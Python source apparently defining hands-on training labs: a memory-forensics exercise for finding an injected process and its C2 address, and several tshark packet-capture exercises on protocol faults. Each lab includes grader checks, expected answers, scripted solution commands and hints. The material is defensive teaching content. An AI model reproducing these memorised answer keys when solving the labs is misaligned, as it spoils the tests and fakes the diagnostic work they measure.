dlab("soc", "soc-memory-forensics-injected-process", "hard", "Find the Injected Process in a Memory Image",
     ticket="EDR isolated the finance laptop. From its memory image, record pid=, parent= (image name) and c2= (address) in findings.txt.",
     symptom="One process on the host is not what its name says.",
     files={"pslist.txt": _PSLIST, "netscan.txt": _NETSCAN, "malfind.txt": _MALFIND, "findings.txt": ""}, editable=("findings.txt",), tools={"vol": _vol},
     tasks=[("The injected process id is recorded", _finding("pid", "4188", "pid= is not the injected process")),
            ("The parent that gives it away is recorded", _finding("parent", "WINWORD.EXE", "parent= should be the image name of its parent")),
            ("The remote address is recorded", _finding("c2", "203.0.113.77", "c2= is not the address it talks to"))],
     fix=["cd /root/work", "vol -f mem.raw windows.malfind", "vol -f mem.raw windows.pslist", "vol -f mem.raw windows.netscan",
          "echo 'pid=4188' > findings.txt", "echo 'parent=WINWORD.EXE' >> findings.txt", "echo 'c2=203.0.113.77' >> findings.txt"],
     partial=[["echo 'pid=4188' > /root/work/findings.txt"]],
     hints=["Start with `vol -f mem.raw windows.malfind`.", "A genuine svchost.exe is started by services.exe.", "netscan links connections to process ids.",
            "pid=4188, its parent from pslist, and the foreign address of that pid."],
     learn=["pslist, netscan and malfind together"], change="", limits="vol prints prepared results of three plugins; no memory image is parsed.")

# ------------------------------------------------------------------------------------------------ Wireshark: tshark on prepared captures


def _match(expr: str, pkt: dict) -> bool:
    """A subset of display filters: protocol names, field ==/!=/>/< value, contains, && || ! and parentheses."""
    tokens = re.findall(r"\(|\)|&&|\|\||!(?!=)|==|!=|>=|<=|>|<|\"[^\"]*\"|[^\s()&|!=<>]+", expr)
    out, i = [], 0
    while i < len(tokens):
        t = tokens[i]
        if t in ("(", ")"):
            out.append(t)
        elif t in ("&&", "and"):
            out.append("and")
        elif t in ("||", "or"):
            out.append("or")
        elif t in ("!", "not"):
            out.append("not")
        elif i + 2 < len(tokens) and tokens[i + 1] in ("==", "!=", ">", "<", ">=", "<=", "contains"):
            op, want = tokens[i + 1], tokens[i + 2].strip('"')
            have = pkt.get(t)
            if have is None:
                value = False
            elif op == "contains":
                value = want in str(have)
            elif op in ("==", "!="):
                value = (str(have) == want) == (op == "==")
            else:
                value = {">": int.__gt__, "<": int.__lt__, ">=": int.__ge__, "<=": int.__le__}[op](int(have), int(want))
            out.append(str(value))
            i += 2
        elif re.fullmatch(r"[\w.]+", t):
            out.append(str(t in pkt["protocols"] or t in pkt))
        else:
            raise SyntaxError(t)
        i += 1
    return bool(eval(compile(" ".join(out), "<filter>", "eval"), {"__builtins__": {}}))  # noqa: S307 - True/False/and/or/not/() only


def _frames(state, expr: str):
    try:
        return [p["n"] for p in load(state, "capture.json") or [] if _match(expr, p)]
    except (SyntaxError, ValueError, TypeError, KeyError):
        return None


def tshark(state, args):
    if "-Y" not in args[:-1]:
        rows = load(state, "capture.json") or []
    else:
        expr = args[args.index("-Y") + 1]
        keep = _frames(state, expr)
        if keep is None:
            return command_fail(f'tshark: "{expr}" is not a valid display filter here')
        rows = [p for p in load(state, "capture.json") or [] if p["n"] in keep]
    verbose = "-V" in args
    return ok("\n".join(f"{p['n']:>3} {p['ip.src']} -> {p['ip.dst']} {p['protocols'][-1].upper()} {p['info']}"
                        + ("".join(f"\n      {k}: {v}" for k, v in p.items() if "." in k and not k.startswith("ip.")) if verbose else "") for p in rows))


def _p(n, src, dst, protocols, info, fields: dict | None = None):
    return {"n": n, "ip.src": src, "ip.dst": dst, "protocols": protocols.split(), "info": info, **(fields or {})}


def _cap_lab(slug, title, difficulty, *, ticket, packets, frames, filter_, question, answer, hints, learn, tools_note=""):
    def right_filter(state):
        got = _frames(state, code(state, "filter.txt").strip()) if code(state, "filter.txt").strip() else None
        return check(got == frames, "filter.txt must select exactly the frames the ticket asks for" + (f" (it selects {len(got)})" if got is not None else ""))

    dlab("wireshark", slug, difficulty, title,
         ticket=f"{ticket} Put a display filter that selects exactly those frames in filter.txt, and {question} in answer.txt.",
         symptom=ticket, files={"capture.json": dumps(packets), "filter.txt": "", "answer.txt": ""}, editable=("filter.txt", "answer.txt"), tools={"tshark": tshark},
         tasks=[("The display filter isolates the frames in question", right_filter),
                ("The finding is recorded", lambda s: check(text(s, "answer.txt").strip() == answer, "answer.txt is not the value asked for"))],
         fix=["cd /root/work", "tshark -r capture.json -V", f"echo '{filter_}' > filter.txt", f"tshark -r capture.json -Y \"$(cat filter.txt)\"", f"echo '{answer}' > answer.txt"],
         partial=[[f"echo '{answer}' > /root/work/answer.txt"]], hints=hints, learn=learn,
         change="", limits="The capture is a prepared packet list with the fields shown by -V; tshark evaluates a subset of display filters on it." + tools_note)


_cap_lab("ws-tshark-http2-reset", "Which HTTP/2 Stream Was Reset?", "medium", ticket="Some calls through the API gateway fail while others on the same TCP connection succeed: find the reset stream.",
         packets=[_p(1, "10.20.3.31", "10.20.3.40", "tcp http2", "HEADERS stream 1 GET /prices", {"http2.streamid": 1, "http2.type": 1}),
                  _p(2, "10.20.3.40", "10.20.3.31", "tcp http2", "HEADERS stream 1 200", {"http2.streamid": 1, "http2.type": 1}),
                  _p(3, "10.20.3.31", "10.20.3.40", "tcp http2", "HEADERS stream 3 GET /stock", {"http2.streamid": 3, "http2.type": 1}),
                  _p(4, "10.20.3.40", "10.20.3.31", "tcp http2", "RST_STREAM stream 3 REFUSED_STREAM", {"http2.streamid": 3, "http2.type": 3})],
         frames=[4], filter_="http2.type == 3", question="the stream id", answer="3",
         hints=["`tshark -r capture.json -V` shows the HTTP/2 fields.", "One TCP connection carries many streams.", "RST_STREAM is frame type 3. Filter on it to find which stream was cancelled.", "Filter http2.type == 3 and read http2.streamid."], learn=["HTTP/2 streams and RST_STREAM"])
_cap_lab("ws-tshark-quic-blocked", "The New Site Falls Back From QUIC", "medium", ticket="Browsers never use HTTP/3 to the shop: find the frames that refuse QUIC.",
         packets=[_p(1, "10.20.9.14", "10.20.1.11", "udp quic", "Initial", {"udp.dstport": 443}), _p(2, "10.20.9.14", "10.20.1.11", "udp quic", "Initial", {"udp.dstport": 443}),
                  _p(3, "10.20.0.1", "10.20.9.14", "icmp udp", "Destination unreachable (Port unreachable)", {"icmp.type": 3, "icmp.code": 3}),
                  _p(4, "10.20.9.14", "10.20.1.11", "tcp", "SYN to 443", {"tcp.dstport": 443})],
         frames=[3], filter_="icmp.type == 3 && icmp.code == 3", question="the blocked UDP port", answer="443",
         hints=["`tshark -r capture.json -V`: look for what answers the UDP Initial packets.", "QUIC runs over UDP; a refusal comes back as ICMP.", "Destination unreachable is ICMP type 3, port unreachable code 3.", "icmp.type == 3 && icmp.code == 3; the Initial packets went to UDP 443."], learn=["QUIC over UDP and ICMP refusals"])
_cap_lab("ws-tshark-path-mtu", "Large Uploads Over the VPN Hang", "hard", ticket="Uploads across the site VPN stall after the handshake: find the router's message and the MTU it reports.",
         packets=[_p(1, "10.20.9.14", "10.40.1.5", "tcp", "SYN MSS=1460"), _p(2, "10.40.1.5", "10.20.9.14", "tcp", "SYN ACK"), _p(3, "10.20.9.14", "10.40.1.5", "tcp", "1460 bytes DF", {"ip.len": 1500}),
                  _p(4, "10.20.0.1", "10.20.9.14", "icmp", "Fragmentation needed", {"icmp.type": 3, "icmp.code": 4, "icmp.mtu": 1400}), _p(5, "10.20.9.14", "10.40.1.5", "tcp", "retransmission 1460 bytes DF", {"ip.len": 1500})],
         frames=[4], filter_="icmp.type == 3 && icmp.code == 4", question="the next-hop MTU", answer="1400",
         hints=["`tshark -r capture.json -V`: compare frame sizes and look for an ICMP message from the router.", "Small packets pass, full-size ones with DF do not.", "Fragmentation needed is ICMP type 3 code 4.", "icmp.type == 3 && icmp.code == 4; read icmp.mtu."], learn=["Path MTU discovery"])
_cap_lab("ws-tshark-tls-keylog", "Read the Decrypted Request That Returns 500", "medium", ticket="With the server's TLS key log loaded, find the request that got a 500.",
         packets=[_p(1, "10.20.9.14", "10.20.3.31", "tcp tls", "Client Hello"), _p(2, "10.20.9.14", "10.20.3.31", "tcp tls http", "GET /health (decrypted)", {"http.request.uri": "/health"}),
                  _p(3, "10.20.3.31", "10.20.9.14", "tcp tls http", "200 (decrypted)", {"http.response.code": 200, "http.response.for.uri": "/health"}),
                  _p(4, "10.20.9.14", "10.20.3.31", "tcp tls http", "POST /orders/export (decrypted)", {"http.request.uri": "/orders/export"}),
                  _p(5, "10.20.3.31", "10.20.9.14", "tcp tls http", "500 (decrypted)", {"http.response.code": 500, "http.response.for.uri": "/orders/export"})],
         frames=[5], filter_="http.response.code == 500", question="the request URI", answer="/orders/export",
         hints=["`tshark -r capture.json -V`: the decrypted HTTP frames carry a response code.", "With a key log the HTTP inside TLS is visible.", "Filter on the response code. Decrypted requests and replies are then visible by status.", "http.response.code == 500; the URI is in the response's for.uri field."], learn=["Decrypting TLS with a key log"],
         tools_note=" The HTTP fields stand for what a key log file would reveal.")
_cap_lab("ws-tshark-sip-rtp", "Calls Connect but One Side Hears Nothing", "hard", ticket="On a failing call, find the SIP answer that advertises an unreachable media address.",
         packets=[_p(1, "10.20.8.11", "10.20.8.2", "udp sip sdp", "INVITE", {"sip.Method": "INVITE", "sdp.connection_info.address": "10.20.8.11"}),
                  _p(2, "10.20.8.2", "10.20.8.11", "udp sip sdp", "200 OK", {"sip.Status-Code": 200, "sdp.connection_info.address": "192.168.99.4"}),
                  _p(3, "10.20.8.11", "192.168.99.4", "udp rtp", "PCMU seq 1"), _p(4, "10.20.8.11", "192.168.99.4", "udp rtp", "PCMU seq 2")],
         frames=[2], filter_="sip.Status-Code == 200", question="the bad media address", answer="192.168.99.4",
         hints=["`tshark -r capture.json -V`: compare the SDP connection address in the INVITE and its answer.", "SIP sets the call up; SDP says where RTP should go.", "Look at the answer to the INVITE. Its status code says why the call did not connect.", "sip.Status-Code == 200 and its sdp.connection_info.address."], learn=["SIP, SDP and RTP"])
_cap_lab("ws-tshark-smb-access-denied", "A User Cannot Open One Folder on the File Server", "medium", ticket="Find the SMB2 response that refuses access, and the share path asked for.",
         packets=[_p(1, "10.20.9.14", "10.20.4.10", "tcp smb2", "Tree Connect \\\\file-srv\\finance", {"smb2.cmd": 3, "smb2.tree": "finance"}), _p(2, "10.20.4.10", "10.20.9.14", "tcp smb2", "Tree Connect ok", {"smb2.cmd": 3, "smb2.nt_status": 0}),
                  _p(3, "10.20.9.14", "10.20.4.10", "tcp smb2", "Create payroll", {"smb2.cmd": 5, "smb2.filename": "payroll"}), _p(4, "10.20.4.10", "10.20.9.14", "tcp smb2", "STATUS_ACCESS_DENIED", {"smb2.cmd": 5, "smb2.nt_status": 3221225506})],
         frames=[4], filter_="smb2.nt_status == 3221225506", question="the name of the folder refused", answer="payroll",
         hints=["`tshark -r capture.json -V`: follow each SMB2 request to the NT status of its response.", "SMB2 puts the result in the NT status of each response.", "0 is success; 3221225506 is access denied.", "smb2.nt_status == 3221225506; the Create before it names the folder."], learn=["SMB2 commands and NT status"])
_cap_lab("ws-tshark-kerberos-skew", "Domain Logins Fail on One Server", "hard", ticket="Find the Kerberos error the server gets and record its error code.",
         packets=[_p(1, "10.20.4.22", "10.20.4.2", "udp kerberos", "AS-REQ", {"kerberos.msg_type": 10}), _p(2, "10.20.4.2", "10.20.4.22", "udp kerberos", "KRB-ERROR KRB_AP_ERR_SKEW", {"kerberos.msg_type": 30, "kerberos.error_code": 37}),
                  _p(3, "10.20.4.22", "10.20.4.9", "udp ntp", "NTP request, no reply", {"udp.dstport": 123})],
         frames=[2], filter_="kerberos.msg_type == 30", question="the error code", answer="37",
         hints=["`tshark -r capture.json -V`: read the KRB-ERROR and what else the server asks for without a reply.", "KRB-ERROR has message type 30. Filter for it and read the error code it carries.", "Error 37 means clock skew; note the unanswered NTP.", "kerberos.msg_type == 30, then kerberos.error_code."], learn=["Kerberos errors and time"])
_cap_lab("ws-tshark-ldap-bind", "An Application Sends Passwords to LDAP in Clear Text", "medium", ticket="Find the simple bind on port 389 and record which account it exposes.",
         packets=[_p(1, "10.20.3.31", "10.20.4.2", "tcp ldap", "bindRequest simple", {"ldap.authentication": "simple", "ldap.name": "svc-report", "tcp.dstport": 389}),
                  _p(2, "10.20.4.2", "10.20.3.31", "tcp ldap", "bindResponse success", {"ldap.resultCode": 0}), _p(3, "10.20.3.32", "10.20.4.2", "tcp tls", "Client Hello to 636", {"tcp.dstport": 636})],
         frames=[1], filter_="ldap.authentication == simple && tcp.dstport == 389", question="the account name", answer="svc-report",
         hints=["`tshark -r capture.json -V`: find the bind requests and the port each one uses.", "A simple bind carries the password as typed; port 389 has no TLS.", "Filter on ldap.authentication and the port.", "ldap.authentication == simple && tcp.dstport == 389."], learn=["LDAP simple bind and LDAPS"])
_cap_lab("ws-tshark-bgp-notification", "The BGP Session to the Provider Keeps Dropping", "medium", ticket="Find the BGP message that closes the session and record its error code.",
         packets=[_p(1, "10.0.0.1", "203.0.113.1", "tcp bgp", "OPEN", {"bgp.type": 1}), _p(2, "203.0.113.1", "10.0.0.1", "tcp bgp", "KEEPALIVE", {"bgp.type": 4}),
                  _p(3, "203.0.113.1", "10.0.0.1", "tcp bgp", "NOTIFICATION Hold Timer Expired", {"bgp.type": 3, "bgp.notify.major_error": 4})],
         frames=[3], filter_="bgp.type == 3", question="the error code", answer="4",
         hints=["`tshark -r capture.json -V`: see which BGP message is sent last on the session.", "BGP closes a session with NOTIFICATION. Its error code and subcode say why the session was closed.", "NOTIFICATION is type 3; code 4 is Hold Timer Expired.", "bgp.type == 3, then bgp.notify.major_error."], learn=["BGP message types"])
_cap_lab("ws-tshark-ipv6-rogue-ra", "Hosts Pick Up a Gateway Nobody Configured", "hard", ticket="Find the router advertisement that does not come from the real router fe80::1, and record its source.",
         packets=[_p(1, "fe80::1", "ff02::1", "ipv6 icmpv6", "Router Advertisement", {"icmpv6.type": 134, "ipv6.src": "fe80::1"}), _p(2, "fe80::20c:29ff:fe3a:99", "ff02::1", "ipv6 icmpv6", "Router Advertisement", {"icmpv6.type": 134, "ipv6.src": "fe80::20c:29ff:fe3a:99"}),
                  _p(3, "fe80::5054:ff:fe12:3", "ff02::2", "ipv6 icmpv6", "Router Solicitation", {"icmpv6.type": 133, "ipv6.src": "fe80::5054:ff:fe12:3"})],
         frames=[2], filter_="icmpv6.type == 134 && ipv6.src != fe80::1", question="the rogue source address", answer="fe80::20c:29ff:fe3a:99",
         hints=["`tshark -r capture.json -V`: list who sends router advertisements.", "Router advertisements are ICMPv6 type 134.", "Exclude the real router by its address. Whatever still sends advertisements is the unwanted device.", "icmpv6.type == 134 && ipv6.src != fe80::1."], learn=["IPv6 neighbour discovery and rogue RAs"])
